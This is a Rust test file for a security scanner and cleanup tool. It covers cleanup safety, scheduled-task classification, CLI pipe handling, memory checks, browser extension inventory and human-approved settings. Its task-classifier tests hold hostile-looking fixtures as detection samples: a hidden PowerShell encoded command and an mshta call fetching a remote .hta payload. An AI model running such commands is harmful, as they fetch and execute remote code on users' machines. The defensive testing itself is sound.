use serde_json::{json, Value};
use sha2::{Digest, Sha256};
use std::fs;
use std::io::Read;
use std::path::{Path, PathBuf};
use std::process::{Command, Stdio};
use std::time::{Duration, Instant};

use RustyScan::{
    agent_core::{
        evaluate_memory_self_test, execute_command, human_approve_and_execute_plan, AgentPolicy,
        CommandContext,
    },
    scan_core::{self, CleanCacheV2},
    settings_core,
    task_core::{parse_and_assess_task_xml, TaskReviewSeverity, TaskState},
};

fn fresh_temp_dir(label: &str) -> PathBuf {
    let dir = std::env::temp_dir().join(format!(
        "rustyscan_v331_{}_{}_{}",
        label,
        std::process::id(),
        std::time::SystemTime::now()
            .duration_since(std::time::UNIX_EPOCH)
            .unwrap()
            .as_nanos()
    ));
    let _ = fs::remove_dir_all(&dir);
    fs::create_dir_all(&dir).unwrap();
    dir
}

fn enable_isolated_agent(data_dir: &Path) -> CommandContext {
    let mut pol = AgentPolicy::load(data_dir);
    pol.enabled = true;
    pol.allow_read = true;
    pol.allow_scoped_write = true;
    pol.save(data_dir).unwrap();
    CommandContext::new_isolated(data_dir.to_path_buf(), "v331-regression", "cli")
}

fn plan_and_approve_settings(ctx: &CommandContext, data_dir: &Path, changes: Value) {
    let plan_resp = execute_command(ctx, "settings.plan_update", &json!({"changes": changes}));
    assert!(
        plan_resp.ok,
        "settings.plan_update failed: {:?}",
        plan_resp.error
    );
    let plan_id = plan_resp.data.unwrap()["plan"]["plan_id"]
        .as_str()
        .unwrap()
        .to_string();
    human_approve_and_execute_plan(data_dir, &plan_id).expect("approve settings plan");
}

fn ctl_bin() -> PathBuf {
    PathBuf::from(env!("CARGO_BIN_EXE_rustyscanctl"))
}

/// Run `rustyscanctl` with piped stdout/stderr and enforce strict bounded EOF timeout.
fn run_ctl_piped_bounded(
    data_dir: &Path,
    args: &[&str],
    timeout: Duration,
) -> (i32, String, String, Duration) {
    let started = Instant::now();
    let mut child = Command::new(ctl_bin())
        .env("RUSTYSCAN_TEST_MODE", "1")
        .env("RUSTYSCAN_DATA_DIR", data_dir)
        .args(args)
        .stdin(Stdio::null())
        .stdout(Stdio::piped())
        .stderr(Stdio::piped())
        .spawn()
        .expect("spawn rustyscanctl");

    let mut out_pipe = child.stdout.take().unwrap();
    let mut err_pipe = child.stderr.take().unwrap();

    let (tx_out, rx_out) = std::sync::mpsc::channel();
    let (tx_err, rx_err) = std::sync::mpsc::channel();

    let h_out = std::thread::spawn(move || {
        let mut s = String::new();
        let _ = out_pipe.read_to_string(&mut s);
        let _ = tx_out.send(s);
    });
    let h_err = std::thread::spawn(move || {
        let mut s = String::new();
        let _ = err_pipe.read_to_string(&mut s);
        let _ = tx_err.send(s);
    });

    let deadline = Instant::now() + timeout;
    let status = loop {
        if let Some(st) = child.try_wait().expect("try_wait") {
            break st;
        }
        if Instant::now() >= deadline {
            let _ = child.kill();
            let _ = child.wait();
            panic!(
                "rustyscanctl {:?} timed out waiting for process exit after {:?}",
                args, timeout
            );
        }
        std::thread::sleep(Duration::from_millis(20));
    };

    let rem = deadline.saturating_duration_since(Instant::now());
    let stdout = rx_out.recv_timeout(rem.max(Duration::from_millis(500))).unwrap_or_else(|_| {
        panic!(
            "PIPED STDOUT HANG DETECTED: rustyscanctl {:?} exited but stdout pipe did not reach EOF within {:?}",
            args, timeout
        )
    });
    let stderr = rx_err.recv_timeout(Duration::from_secs(2)).unwrap_or_else(|_| {
        panic!(
            "PIPED STDERR HANG DETECTED: rustyscanctl {:?} exited but stderr pipe did not reach EOF",
            args
        )
    });
    let _ = h_out.join();
    let _ = h_err.join();

    (
        status.code().unwrap_or(-1),
        stdout,
        stderr,
        started.elapsed(),
    )
}

#[test]
fn p0_1_cleanup_safety_categories_exclusions_ancestor_guard_no_root_and_catalog() {
    let root = fresh_temp_dir("p0_1_cleanup");
    let data = root.join("data");
    let user_tree = root.join("UserWork");
    fs::create_dir_all(&data).unwrap();
    fs::create_dir_all(user_tree.join("Crashpad")).unwrap();
    fs::create_dir_all(user_tree.join("GPUCache")).unwrap();
    fs::create_dir_all(user_tree.join("excluded_proj")).unwrap();

    // Exact 7-item disposable fixture tree from Windows feedback
    fs::write(user_tree.join("draft.bak"), b"user backup draft").unwrap();
    fs::write(user_tree.join("active.tmp"), b"active working tmp").unwrap();
    fs::write(user_tree.join("diagnostic.dmp"), b"crash dump bytes").unwrap();
    fs::write(user_tree.join("Crashpad").join("report.dmp"), b"crashpad").unwrap();
    fs::write(
        user_tree.join("GPUCache").join("personal_notes.txt"),
        b"important user notes inside gpucache",
    )
    .unwrap();
    fs::write(user_tree.join("app.log"), b"log line 1\nlog line 2\n").unwrap();
    fs::write(
        user_tree.join("excluded_proj").join("project.tmp"),
        b"project temp inside excluded dir",
    )
    .unwrap();

    let ctx = enable_isolated_agent(&data);

    // 1. Default preview on unverified user tree must preselect ZERO items
    let prev = execute_command(
        &ctx,
        "cleanup.preview",
        &json!({"root": user_tree.to_str().unwrap()}),
    );
    assert!(prev.ok, "cleanup.preview failed: {:?}", prev.error);
    let pd = prev.data.unwrap();
    assert_eq!(
        pd["preselected_count"].as_u64().unwrap(),
        0,
        "ZERO unverified user fixtures may be preselected: {pd}"
    );
    let items = pd["items"].as_array().unwrap();
    assert!(
        items
            .iter()
            .all(|it| it["preselected"].as_bool() == Some(false)),
        "Every user-tree candidate must default unselected"
    );
    // GPUCache containing personal_notes.txt must be explicitly blocked (mixed content)
    let gpucache_item = items
        .iter()
        .find(|it| {
            it["path"]
                .as_str()
                .unwrap_or("")
                .to_ascii_lowercase()
                .contains("gpucache")
        })
        .expect("GPUCache should appear as inspected/blocked candidate");
    assert_eq!(gpucache_item["blocked"].as_bool(), Some(true));
    assert_eq!(gpucache_item["mixed_content"].as_bool(), Some(true));
    assert_eq!(gpucache_item["preselected"].as_bool(), Some(false));

    // 2. Selecting ONLY category "logs" must filter preview (NOT unchanged!)
    let logs_only = execute_command(
        &ctx,
        "cleanup.preview",
        &json!({"root": user_tree.to_str().unwrap(), "categories": ["logs"]}),
    );
    assert!(logs_only.ok);
    let log_items = logs_only.data.unwrap()["items"].as_array().unwrap().clone();
    assert_eq!(
        log_items.len(),
        1,
        "Choosing only logs must return only app.log, got: {log_items:?}"
    );
    assert!(log_items[0]["path"].as_str().unwrap().ends_with("app.log"));
    assert_eq!(log_items[0]["preselected"].as_bool(), Some(false));

    // 3. Saved exclusion in AppSettings must exclude project.tmp AND protect ancestor cache folders
    let excl_dir = user_tree.join("excluded_proj");
    let app_cache_root = root
        .join("AppData")
        .join("Local")
        .join("BraveSoftware")
        .join("Brave-Browser")
        .join("User Data")
        .join("Default")
        .join("Cache")
        .join("Cache_Data");
    fs::create_dir_all(&app_cache_root).unwrap();
    fs::write(app_cache_root.join("data_0"), vec![0u8; 4096]).unwrap();
    fs::write(app_cache_root.join("f_000001"), vec![1u8; 2048]).unwrap();

    let keep_nested = app_cache_root.join("pinned_keep");
    fs::create_dir_all(&keep_nested).unwrap();
    fs::write(keep_nested.join("keep.dat"), b"keep").unwrap();

    plan_and_approve_settings(
        &ctx,
        &data,
        json!({
            "cleanup.excluded_paths": [
                excl_dir.to_string_lossy().to_string(),
                keep_nested.to_string_lossy().to_string()
            ]
        }),
    );

    let after_excl = execute_command(
        &ctx,
        "cleanup.preview",
        &json!({"root": user_tree.to_str().unwrap()}),
    );
    let after_items = after_excl.data.unwrap()["items"]
        .as_array()
        .unwrap()
        .clone();
    assert!(
        !after_items
            .iter()
            .any(|it| { it["path"].as_str().unwrap_or("").contains("project.tmp") }),
        "Saved excluded folder's project.tmp must be completely excluded"
    );

    // Ancestor of excluded path inside verified app cache must NEVER be preselected/eligible for deletion
    let cache_prev = execute_command(
        &ctx,
        "cleanup.preview",
        &json!({"root": root.join("AppData").to_str().unwrap()}),
    );
    assert!(cache_prev.ok);
    let cache_items = cache_prev.data.unwrap()["items"]
        .as_array()
        .unwrap()
        .clone();
    for it in &cache_items {
        let p = it["path"].as_str().unwrap_or("");
        if p.contains("Cache_Data") {
            assert_eq!(
                it["preselected"].as_bool(),
                Some(false),
                "Ancestor of excluded path must NEVER be preselected: {it}"
            );
            assert_eq!(
                it["blocked"].as_bool(),
                Some(true),
                "Ancestor of excluded path must be blocked: {it}"
            );
        }
    }

    // 4. Missing root reports explicit `absent` scope_state (never silent empty)
    let missing_prev = execute_command(
        &ctx,
        "cleanup.preview",
        &json!({"root": root.join("does_not_exist_anywhere").to_str().unwrap()}),
    );
    assert!(missing_prev.ok);
    assert_eq!(
        missing_prev.data.unwrap()["scope_state"].as_str(),
        Some("absent")
    );

    // 5. No-root preview under isolated test mode reports explicit `isolated_test_mode`
    let no_root = execute_command(&ctx, "cleanup.preview", &json!({}));
    assert!(no_root.ok);
    let nrd = no_root.data.unwrap();
    assert_eq!(
        nrd["scope_state"].as_str(),
        Some("isolated_test_mode"),
        "No-root preview in isolated mode must not silently look like an empty real scan"
    );
    assert!(
        nrd["status_reason"].as_str().is_some_and(|s| !s.is_empty()),
        "No-root preview must include an explicit scope_note"
    );

    // 6. cleanup.catalog exposes all 289 entries, 134 empty-path entries, and 12 Brave entries
    let cat = execute_command(&ctx, "cleanup.catalog", &json!({}));
    assert!(cat.ok);
    let cd = cat.data.unwrap();
    assert_eq!(cd["summary"]["total_entries"].as_u64(), Some(289));
    assert_eq!(cd["summary"]["unsupported_no_paths"].as_u64(), Some(134));
    assert_eq!(cd["summary"]["brave_entries"].as_array().unwrap().len(), 12);

    let _ = fs::remove_dir_all(&root);
}

#[test]
fn p0_2_scheduled_task_xml_false_positive_and_legacy_v1_tagging() {
    // 1. Standard Windows Task Scheduler XML with xmlns="http://schemas.microsoft.com/windows/2004/02/mit/task"
    let benign_xml = r#"<?xml version="1.0" encoding="UTF-16"?>
<Task version="1.4" xmlns="http://schemas.microsoft.com/windows/2004/02/mit/task">
  <RegistrationInfo>
    <Author>Microsoft Corporation</Author>
    <Description>See https://aka.ms/windows-docs for details. Uses http://schemas.microsoft.com/windows/2004/02/mit/task</Description>
  </RegistrationInfo>
  <Settings><Enabled>true</Enabled></Settings>
  <Actions Context="Author">
    <Exec>
      <Command>%windir%\system32\sc.exe</Command>
      <Arguments>start w32time task_started</Arguments>
    </Exec>
  </Actions>
</Task>"#;
    let a1 = parse_and_assess_task_xml(
        r"\Microsoft\Windows\Time Synchronization\SynchronizeTime",
        TaskState::Enabled,
        Some(benign_xml),
    );
    assert_eq!(
        a1.severity,
        TaskReviewSeverity::Info,
        "Benign Windows task must NOT be flagged: {a1:?}"
    );
    assert!(a1.observed_capabilities.is_empty());
    assert!(a1.xml_namespace_ignored);
    assert_eq!(a1.classifier_version, 2);
    assert_eq!(a1.state, TaskState::Enabled);

    // 2. Disabled task with suspicious command retains state=Disabled and flags observed capability (NOT signature match)
    let disabled_susp = r#"<?xml version="1.0"?>
<Task xmlns="http://schemas.microsoft.com/windows/2004/02/mit/task">
  <Settings><Enabled>false</Enabled></Settings>
  <Actions>
    <Exec>
      <Command>powershell.exe</Command>
      <Arguments>-NoP -W Hidden -EncodedCommand SQBFAFgA</Arguments>
    </Exec>
  </Actions>
</Task>"#;
    let a2 = parse_and_assess_task_xml(
        r"\Custom\DisabledLoader",
        TaskState::Disabled,
        Some(disabled_susp),
    );
    assert!(!a2.observed_capabilities.is_empty());
    assert!(!a2.is_signature_match);
    assert_eq!(a2.state, TaskState::Disabled);

    // 3. Multi-action task: first action benign, second action suspicious
    let multi_xml = r#"<?xml version="1.0"?>
<Task xmlns="http://schemas.microsoft.com/windows/2004/02/mit/task">
  <Actions>
    <Exec><Command>C:\Program Files\App\updater.exe</Command></Exec>
    <Exec><Command>mshta.exe</Command><Arguments>http://example.invalid/payload.hta</Arguments></Exec>
  </Actions>
</Task>"#;
    let a3 = parse_and_assess_task_xml(r"\Custom\MultiAction", TaskState::Running, Some(multi_xml));
    assert_eq!(a3.severity, TaskReviewSeverity::Review);
    assert_eq!(a3.state, TaskState::Running);
    assert_eq!(a3.actions.len(), 2);

    // 4. Legacy v1 scheduled task finding in report is tagged in alerts.list without erasing history
    let root = fresh_temp_dir("p0_2_legacy");
    let data = root.join("data");
    fs::create_dir_all(data.join("Reports")).unwrap();
    let legacy_report = json!({
        "date": "2026-01-01 00:00:00",
        "mode": "quick",
        "findings": [
            ["Warn", "Task", "\\Microsoft\\Windows\\UpdateOrchestrator\\Schedule Scan", "Task action uses a script host, temp path, or download URL."]
        ]
    });
    fs::write(
        data.join("Reports").join("quick.json"),
        serde_json::to_string_pretty(&legacy_report).unwrap(),
    )
    .unwrap();
    let ctx = enable_isolated_agent(&data);
    let al = execute_command(&ctx, "alerts.list", &json!({}));
    assert!(al.ok);
    let alerts = al.data.unwrap()["alerts"].as_array().unwrap().clone();
    assert_eq!(alerts.len(), 1);
    assert_eq!(
        alerts[0]["legacy_v1_superseded_candidate"].as_bool(),
        Some(true)
    );
    assert_eq!(alerts[0]["classifier_version"].as_u64(), Some(1));

    let _ = fs::remove_dir_all(&root);
}

#[test]
fn p0_3_piped_cli_eof_no_hang_on_async_scan_and_monitor_lifecycle() {
    let root = fresh_temp_dir("p0_3_piped_eof");
    let data = root.join("data");
    let scan_dir = root.join("scan_target");
    fs::create_dir_all(&data).unwrap();
    fs::create_dir_all(&scan_dir).unwrap();
    for i in 0..40 {
        fs::write(scan_dir.join(format!("sample_{i}.txt")), b"clean test file").unwrap();
    }
    let _ctx = enable_isolated_agent(&data);

    // 1. scan start --async MUST return and close piped stdout/stderr cleanly (no inherited pipe hang)
    let (code, stdout, stderr, elapsed) = run_ctl_piped_bounded(
        &data,
        &[
            "scan",
            "start",
            "--path",
            scan_dir.to_str().unwrap(),
            "--async",
            "--json",
        ],
        Duration::from_secs(10),
    );
    assert_eq!(
        code, 0,
        "scan start --async failed: stderr={stderr} stdout={stdout}"
    );
    assert!(
        elapsed < Duration::from_secs(8),
        "scan start --async took too long ({elapsed:?})"
    );
    let scan_val: Value =
        serde_json::from_str(&stdout).expect("valid JSON from scan start --async");
    assert_eq!(scan_val["ok"].as_bool(), Some(true));
    let job_id = scan_val["data"]["job_id"].as_str().unwrap().to_string();

    // Wait cleanly for async job to finish so temp dir cleanup is deterministic
    let (wcode, wout, _, _) = run_ctl_piped_bounded(
        &data,
        &[
            "jobs",
            "wait",
            "--job-id",
            &job_id,
            "--timeout-ms",
            "8000",
            "--json",
        ],
        Duration::from_secs(10),
    );
    assert_eq!(wcode, 0, "jobs wait failed: {wout}");

    // 2. monitor start MUST return immediately and reach piped EOF without hanging
    let (mcode, mout, merr, melapsed) = run_ctl_piped_bounded(
        &data,
        &["monitor", "start", "--json"],
        Duration::from_secs(10),
    );
    assert_eq!(
        mcode, 0,
        "monitor start failed: stderr={merr} stdout={mout}"
    );
    assert!(melapsed < Duration::from_secs(8));
    let mval: Value = serde_json::from_str(&mout).expect("valid JSON from monitor start");
    assert_eq!(mval["ok"].as_bool(), Some(true));

    // 3. monitor restart MUST return immediately and reach piped EOF without hanging
    let (rcode, rout, rerr, relapsed) = run_ctl_piped_bounded(
        &data,
        &["monitor", "restart", "--json"],
        Duration::from_secs(10),
    );
    assert_eq!(
        rcode, 0,
        "monitor restart failed: stderr={rerr} stdout={rout}"
    );
    assert!(relapsed < Duration::from_secs(8));
    let rval: Value = serde_json::from_str(&rout).expect("valid JSON from monitor restart");
    assert_eq!(rval["ok"].as_bool(), Some(true));

    // 4. monitor stop cleans up background worker completely
    let (scode, sout, serr, _) = run_ctl_piped_bounded(
        &data,
        &["monitor", "stop", "--json"],
        Duration::from_secs(10),
    );
    assert_eq!(scode, 0, "monitor stop failed: stderr={serr} stdout={sout}");

    let _ = fs::remove_dir_all(&root);
}

#[test]
fn p0_4_memory_self_test_explained_partial_vs_invalid_states() {
    let valid_snap = json!({
        "breakdown": {
            "usable_physical_bytes": 16_000_000_000_u64,
            "in_use_bytes": 10_000_000_000_u64,
            "available_physical_bytes": 6_000_000_000_u64
        }
    });

    // 1. Explained non-elevated Windows partial coverage -> PASS with structured warning
    let explained_partial = json!({
        "count": 88,
        "collector": {
            "status": "partial",
            "last_error": null,
            "age_secs": 1,
            "coverage": {
                "accessible": 190,
                "inaccessible": 24,
                "notes": ["24 protected/elevated processes could not be opened without administrator privileges"]
            }
        }
    });
    let v1 = evaluate_memory_self_test(&explained_partial, Some(&valid_snap));
    assert!(v1.passed, "Explained partial coverage must pass: {v1:?}");
    assert!(
        v1.warning.is_some(),
        "Explained partial coverage must carry a structured warning"
    );

    // 2. Fresh complete coverage -> PASS without warning
    let fresh = json!({
        "count": 95,
        "collector": {
            "status": "fresh",
            "last_error": null,
            "age_secs": 1,
            "coverage": {
                "accessible": 210,
                "inaccessible": 0,
                "notes": []
            }
        }
    });
    let v2 = evaluate_memory_self_test(&fresh, Some(&valid_snap));
    assert!(v2.passed, "Fresh coverage must pass: {v2:?}");
    assert!(v2.warning.is_none());

    // 3. Empty group list -> FAIL
    let empty = json!({
        "count": 0,
        "collector": {
            "status": "partial",
            "last_error": null,
            "age_secs": 1,
            "coverage": {
                "accessible": 0,
                "inaccessible": 10,
                "notes": []
            }
        }
    });
    let v3 = evaluate_memory_self_test(&empty, Some(&valid_snap));
    assert!(!v3.passed, "Empty memory groups must FAIL");

    // 4. Stale or error state -> FAIL
    let stale_err = json!({
        "count": 40,
        "collector": {
            "status": "stale",
            "last_error": "GlobalMemoryStatusEx failed",
            "age_secs": 45,
            "coverage": {
                "accessible": 40,
                "inaccessible": 5,
                "notes": []
            }
        }
    });
    let v4 = evaluate_memory_self_test(&stale_err, Some(&valid_snap));
    assert!(!v4.passed, "Stale/error state must FAIL");

    // 5. Unexplained partial (inaccessible == 0) OR broken RAM arithmetic -> FAIL
    let unexplained_partial = json!({
        "count": 40,
        "collector": {
            "status": "partial",
            "last_error": null,
            "age_secs": 1,
            "coverage": {
                "accessible": 40,
                "inaccessible": 0,
                "notes": []
            }
        }
    });
    assert!(
        !evaluate_memory_self_test(&unexplained_partial, Some(&valid_snap)).passed,
        "Unexplained partial (0 inaccessible) must FAIL"
    );

    let bad_ram = json!({
        "breakdown": {
            "usable_physical_bytes": 16_000_000_000_u64,
            "in_use_bytes": 15_000_000_000_u64,
            "available_physical_bytes": 10_000_000_000_u64
        }
    });
    assert!(
        !evaluate_memory_self_test(&explained_partial, Some(&bad_ram)).passed,
        "Impossible RAM arithmetic must FAIL"
    );
}

#[test]
fn p1_1_brave_chromium_profiles_extensions_locales_permissions_and_cache_classes() {
    let root = fresh_temp_dir("p1_1_brave");
    let data = root.join("data");
    let brave_ud = root.join("BraveUserData");
    fs::create_dir_all(&data).unwrap();
    fs::create_dir_all(&brave_ud).unwrap();

    // Shared ShaderCache
    fs::create_dir_all(brave_ud.join("ShaderCache")).unwrap();
    fs::write(
        brave_ud.join("ShaderCache").join("shader.bin"),
        vec![7u8; 4096],
    )
    .unwrap();

    // Local State with friendly names for 3 profiles (including Profile 1 with NO Extensions/ folder)
    let local_state = json!({
        "profile": {
            "info_cache": {
                "Default": { "name": "Personal", "gaia_name": "Personal" },
                "Profile 1": { "name": "Work Clean Profile" },
                "Profile 2": { "name": "Research Lab" }
            }
        }
    });
    fs::write(
        brave_ud.join("Local State"),
        serde_json::to_string_pretty(&local_state).unwrap(),
    )
    .unwrap();

    // Profile: Default (has 1 active localized extension + 1 disabled extension + caches + protected stores)
    let def = brave_ud.join("Default");
    fs::create_dir_all(def.join("Cache").join("Cache_Data")).unwrap();
    fs::create_dir_all(def.join("Service Worker").join("CacheStorage")).unwrap();
    fs::create_dir_all(def.join("IndexedDB")).unwrap();
    fs::create_dir_all(def.join("Local Storage")).unwrap();
    fs::write(
        def.join("Cache").join("Cache_Data").join("c0"),
        vec![1u8; 8192],
    )
    .unwrap();
    fs::write(
        def.join("Service Worker")
            .join("CacheStorage")
            .join("sw.db"),
        vec![2u8; 16384],
    )
    .unwrap();
    fs::write(def.join("IndexedDB").join("idb.ldb"), vec![3u8; 8192]).unwrap();
    fs::write(def.join("Local Storage").join("ls.ldb"), vec![4u8; 4096]).unwrap();

    let ext1_id = "aaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaa";
    let ext1_old = def.join("Extensions").join(ext1_id).join("1.0.0_0");
    let ext1_new = def.join("Extensions").join(ext1_id).join("2.1.0_0");
    fs::create_dir_all(ext1_old.clone()).unwrap();
    fs::create_dir_all(ext1_new.join("_locales").join("en")).unwrap();
    fs::write(
        ext1_old.join("manifest.json"),
        serde_json::to_string(&json!({"name": "Old Name", "version": "1.0.0"})).unwrap(),
    )
    .unwrap();
    fs::write(
        ext1_new.join("manifest.json"),
        serde_json::to_string(&json!({
            "name": "__MSG_extName__",
            "version": "2.1.0",
            "default_locale": "en",
            "permissions": ["storage", "tabs"],
            "optional_permissions": ["downloads"],
            "host_permissions": ["https://example.com/*"],
            "optional_host_permissions": ["<all_urls>"]
        }))
        .unwrap(),
    )
    .unwrap();
    fs::write(
        ext1_new.join("_locales").join("en").join("messages.json"),
        serde_json::to_string(&json!({"extName": {"message": "Localized Guard Helper"}})).unwrap(),
    )
    .unwrap();

    let def_prefs = json!({
        "profile": { "name": "Personal" },
        "extensions": {
            "settings": {
                ext1_id: {
                    "state": 1,
                    "path": format!("{ext1_id}/2.1.0_0"),
                    "active_permissions": {
                        "api": ["storage", "tabs"],
                        "explicit_host": ["https://example.com/*"]
                    }
                }
            }
        }
    });
    fs::write(
        def.join("Preferences"),
        serde_json::to_string_pretty(&def_prefs).unwrap(),
    )
    .unwrap();

    // Profile 1: exists with Preferences, ZERO Extensions/ folder — must still appear in `profiles`!
    let p1 = brave_ud.join("Profile 1");
    fs::create_dir_all(&p1).unwrap();
    fs::write(
        p1.join("Preferences"),
        serde_json::to_string(&json!({"profile": {"name": "Work Clean Profile"}})).unwrap(),
    )
    .unwrap();

    // Profile 2: missing Preferences file -> multiple versions on disk must be listed with state="unknown"
    let p2 = brave_ud.join("Profile 2");
    let ext2_id = "bbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbb";
    for ver in ["1.0_0", "1.2_0"] {
        let d = p2.join("Extensions").join(ext2_id).join(ver);
        fs::create_dir_all(&d).unwrap();
        fs::write(
            d.join("manifest.json"),
            serde_json::to_string(&json!({"name": "MultiVer Ext", "version": ver})).unwrap(),
        )
        .unwrap();
    }

    let ctx = enable_isolated_agent(&data);
    let res = execute_command(
        &ctx,
        "browsers.list",
        &json!({"root": brave_ud.to_str().unwrap(), "browser": "Brave"}),
    );
    assert!(res.ok, "browsers.list failed: {:?}", res.error);
    let d = res.data.unwrap();

    let profiles = d["profiles"].as_array().unwrap();
    let extensions = d["extensions"].as_array().unwrap();
    assert_eq!(
        profiles.len(),
        3,
        "Must report all 3 profiles including Profile 1 without Extensions/: {profiles:?}"
    );
    assert!(
        profiles
            .iter()
            .any(|p| p["profile_id"].as_str() == Some("Profile 1")
                && p["display_name"].as_str() == Some("Work Clean Profile")),
        "Profile 1 must retain display name even with 0 extensions"
    );

    // Localized active extension in Default (only active 2.1.0_0, NOT stale 1.0.0_0!)
    let def_exts: Vec<&Value> = extensions
        .iter()
        .filter(|e| e["profile_id"].as_str() == Some("Default"))
        .collect();
    assert_eq!(
        def_exts.len(),
        1,
        "Preferences active path picks deterministic version: {def_exts:?}"
    );
    assert_eq!(def_exts[0]["name"].as_str(), Some("Localized Guard Helper"));
    assert_eq!(def_exts[0]["version"].as_str(), Some("2.1.0"));
    assert_eq!(def_exts[0]["enabled_state"].as_str(), Some("enabled"));
    assert_eq!(
        def_exts[0]["optional_host_permissions"]
            .as_array()
            .unwrap()
            .len(),
        1
    );
    assert_eq!(
        def_exts[0]["required_permissions"]
            .as_array()
            .unwrap()
            .len(),
        2
    );

    // Profile 2 without Preferences lists both disk versions as state="unknown"
    let p2_exts: Vec<&Value> = extensions
        .iter()
        .filter(|e| e["profile_id"].as_str() == Some("Profile 2"))
        .collect();
    assert_eq!(
        p2_exts.len(),
        2,
        "Without Preferences both disk versions listed as unknown"
    );
    assert!(p2_exts
        .iter()
        .all(|e| e["enabled_state"].as_str() == Some("unknown")));

    // Cache-class accounting separates reclaimable vs protected (Service Worker/IndexedDB/Local Storage)
    let inv = d["total_inventory_bytes"].as_u64().unwrap();
    let recl = d["total_reclaimable_bytes"].as_u64().unwrap();
    let prot = d["total_protected_bytes"].as_u64().unwrap();
    assert_eq!(
        recl,
        4096 + 8192,
        "Only ShaderCache + HTTP Cache are reclaimable"
    );
    assert_eq!(
        prot,
        16384 + 8192 + 4096,
        "Service Worker + IndexedDB + Local Storage must be protected"
    );
    assert_eq!(inv, recl + prot);

    let _ = fs::remove_dir_all(&root);
}

#[test]
fn p1_2_all_settings_runtime_effects_and_no_cli_flag_override() {
    let root = fresh_temp_dir("p1_2_settings");
    let data = root.join("data");
    let scan_dir = root.join("depth_tree");
    fs::create_dir_all(&data).unwrap();
    fs::create_dir_all(
        scan_dir
            .join("lvl1")
            .join("lvl2")
            .join("lvl3")
            .join("lvl4")
            .join("lvl5"),
    )
    .unwrap();

    // 1. Verify all 52 schema entries have non-empty runtime_consumer and effective_timing (zero nulls/blanks)
    let schema = settings_core::settings_schema();
    assert_eq!(schema.len(), 52);
    for entry in &schema {
        assert!(
            !entry.runtime_consumer.trim().is_empty(),
            "Setting {} missing runtime_consumer",
            entry.key
        );
        assert!(
            !entry.effective_timing.trim().is_empty(),
            "Setting {} missing effective_timing",
            entry.key
        );
    }

    // Create a matching file at depth 0 and depth 3, plus a ZIP containing a matching entry
    let match_bytes = b"rustyscan-v331-settings-effect-payload";
    let h_match = hex::encode(Sha256::digest(match_bytes));
    scan_core::import_signature_list(&data, &format!("{h_match}:*:SettingsEffectRule")).unwrap();

    fs::write(scan_dir.join("top_clean.txt"), b"clean top").unwrap();
    fs::write(
        scan_dir
            .join("lvl1")
            .join("lvl2")
            .join("lvl3")
            .join("lvl4")
            .join("lvl5")
            .join("deep_match.txt"),
        match_bytes,
    )
    .unwrap();

    // Also build a zip archive containing the matching payload
    let zip_dir = root.join("zip_tree");
    fs::create_dir_all(&zip_dir).unwrap();
    {
        let f = fs::File::create(zip_dir.join("bundle.zip")).unwrap();
        let mut zw = zip::ZipWriter::new(f);
        let opts = zip::write::SimpleFileOptions::default();
        zw.start_file("inside_match.txt", opts).unwrap();
        use std::io::Write;
        zw.write_all(match_bytes).unwrap();
        zw.finish().unwrap();
    }

    let ctx = enable_isolated_agent(&data);

    // 2. Direct settings.apply on safe preference returns stored + pending_restart;
    //    protection settings go through human-approved settings.plan_update
    let s_ui = execute_command(
        &ctx,
        "settings.apply",
        &json!({"changes": {"appearance.density": "compact"}}),
    );
    assert!(s_ui.ok, "settings.apply UI failed: {:?}", s_ui.error);
    let d1 = s_ui.data.unwrap();
    assert!(d1["stored"].is_object());
    assert!(d1["pending_restart"].is_boolean());
    assert!(d1["runtime_effects"].is_array());

    // Protection settings require plan_update + human approval
    let blocked_direct = execute_command(
        &ctx,
        "settings.apply",
        &json!({"changes": {"scan.archives_enabled": false}}),
    );
    assert!(!blocked_direct.ok);
    assert_eq!(
        blocked_direct.error.as_ref().unwrap().code,
        "ERR_PLAN_REQUIRED"
    );

    plan_and_approve_settings(
        &ctx,
        &data,
        json!({"scan.max_depth": 4, "scan.archives_enabled": false, "rules_cache.clean_cache_enabled": false}),
    );

    let depth_scan = execute_command(
        &ctx,
        "scan.start",
        &json!({"path": scan_dir.to_str().unwrap()}),
    );
    assert!(depth_scan.ok);
    assert_eq!(
        depth_scan.data.unwrap()["summary"]["matches"].as_u64(),
        Some(0),
        "max_depth=1 must skip depth-3 file"
    );
    // clean_cache_enabled=false must NOT populate clean cache entries
    assert_eq!(
        CleanCacheV2::entry_count_in(&data),
        0,
        "clean_cache_enabled=false must write 0 cache entries"
    );

    // 3. CLI `rustyscanctl scan start` WITHOUT `--archives` MUST respect saved `scan.archives_enabled = false`!
    let (code, stdout, stderr, _) = run_ctl_piped_bounded(
        &data,
        &[
            "scan",
            "start",
            "--path",
            zip_dir.to_str().unwrap(),
            "--json",
        ],
        Duration::from_secs(10),
    );
    assert_eq!(code, 0, "CLI zip scan failed: {stderr}");
    let zval: Value = serde_json::from_str(&stdout).unwrap();
    assert_eq!(
        zval["data"]["summary"]["matches"].as_u64(),
        Some(0),
        "Omitting --archives on CLI must NOT override saved scan.archives_enabled=false!"
    );

    // Now enable archives + raise max_depth -> BOTH deep file and zip match!
    plan_and_approve_settings(
        &ctx,
        &data,
        json!({"scan.max_depth": 8, "scan.archives_enabled": true, "scan.worker_threads": 2}),
    );

    let depth_scan2 = execute_command(
        &ctx,
        "scan.start",
        &json!({"path": scan_dir.to_str().unwrap()}),
    );
    assert_eq!(
        depth_scan2.data.unwrap()["summary"]["matches"].as_u64(),
        Some(1)
    );

    let (code2, stdout2, _, _) = run_ctl_piped_bounded(
        &data,
        &[
            "scan",
            "start",
            "--path",
            zip_dir.to_str().unwrap(),
            "--json",
        ],
        Duration::from_secs(10),
    );
    assert_eq!(code2, 0);
    let zval2: Value = serde_json::from_str(&stdout2).unwrap();
    assert_eq!(
        zval2["data"]["summary"]["matches"].as_u64(),
        Some(1),
        "With scan.archives_enabled=true, omitted --archives scans inside zip"
    );

    // 4. reports_privacy.redact_paths_in_exports=true redacts paths in report.export
    plan_and_approve_settings(
        &ctx,
        &data,
        json!({"reports_privacy.redact_paths_in_exports": true}),
    );
    let exp_out = root.join("redacted_export.json");
    let exp = execute_command(
        &ctx,
        "report.export",
        &json!({"format": "json", "out": exp_out.to_str().unwrap()}),
    );
    assert!(exp.ok);
    let raw_export = fs::read_to_string(&exp_out).unwrap();
    assert!(
        !raw_export.contains(root.to_str().unwrap()),
        "redact_paths_in_exports=true must redact full local directory path from exported report"
    );

    let _ = fs::remove_dir_all(&root);
}

#[test]
